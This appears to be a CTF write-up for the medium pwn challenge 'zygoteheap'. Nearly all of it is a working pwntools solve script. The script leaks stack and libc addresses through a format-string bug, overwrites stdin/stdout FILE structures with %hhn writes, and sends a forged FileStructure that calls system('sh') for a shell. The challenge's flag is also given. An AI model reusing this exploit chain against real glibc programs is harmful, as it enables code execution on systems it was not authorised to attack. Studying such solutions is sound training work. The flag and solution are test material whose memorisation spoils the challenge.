# zygoteheap

| | |
|---|---|
| **Category** | Pwn |
| **Difficulty** | Medium |
| **Author** | Water (shuizhuimiaoman) |
| **Phase** | Wave 2 |

**Challenge Description:**

> we're running out of synonyms for "baby"

---

## Solve script

```python
from pwn import *

elf = context.binary = ELF('./main_patched')
libc = ELF('./libc.so.6', checksec=False)
ld = ELF('./ld-linux-x86-64.so.2', checksec=False)

context.log_level = 'debug'
context.terminal = 'kitty'

# p = process()
p = remote('localhost',1337)

# gdb.attach(p)

sl = lambda d: p.sendline(d)
sla = lambda r, d: p.sendlineafter(r, d)
sa = lambda r, d: p.sendafter(r,d)
s = lambda d: p.send(d)
r = lambda d: p.recv(d)
ru = lambda d: p.recvuntil(d)
rl = lambda: p.recvline()
ua = lambda d: u64(d.ljust(8, b'\x00'))

opt = lambda o: sla(b'> ',str(o).encode())
arg = lambda a: sla(b': ',str(a).encode() if type(a) == int else a)

opt(1)
arg(0)
arg(0xff)
arg(b'A')

def printf(payload,drop=False):
    opt(4)
    arg(0)
    arg(payload+b'\0')
    opt(3)
    arg(0)
    if drop: return
    return ru(b'1. C')[:-4]

leaks = [int(x[2:],16) for x in printf(b"%8$p %13$p").split()]
stack = leaks[0]
print('stack',hex(stack))
libc.address = leaks[1]-0x2a1ca
print('libc',hex(libc.address))

addr = libc.sym._IO_2_1_stdin_+0x40
dat = libc.sym._IO_2_1_stdout_+0xf0
lsb = addr % 256

for i in range(8):
    printf(f'%{((stack+0x100+i) % 256)+256}c%12$hhn'.encode())
    printf(f'%{(addr % 256)+256}c%32$hhn'.encode())
    addr >>= 8

printf(f'%{((stack+0x100) % 256)+256}c%12$hhn'.encode())
for i in range(8):
    printf(f'%{lsb+i+256}c%32$hhn'.encode())
    printf(f'%{(dat % 256)+256}c%44$hhn'.encode())
    dat >>= 8

addr = libc.sym._IO_2_1_stdin_+0x38
dat = libc.sym._IO_2_1_stdout_

for i in range(8):
    printf(f'%{((stack+0x100+i) % 256)+256}c%12$hhn'.encode())
    printf(f'%{(addr % 256)+256}c%32$hhn'.encode())
    addr >>= 8
printf(f'%{dat % 65536}c%44$hn'.encode())

fs_addr = libc.sym._IO_2_1_stdout_

fs = FileStructure()
fs.flags = u64(b"  " + b"sh".ljust(6, b"\x00"))
fs._IO_write_base = 0
fs._IO_write_ptr = 1
fs._lock = fs_addr+0x10 # Should be null
fs.chain = libc.sym.system
fs._codecvt = fs_addr
fs._wide_data = fs_addr - 0x48
fs.vtable = libc.sym._IO_wfile_jumps

sla(b'> ',bytes(fs))

p.interactive()


input()
```

## Flag

```text
GCTF26{oops_i_lied_this_isnt_a_heap_challenge}
```
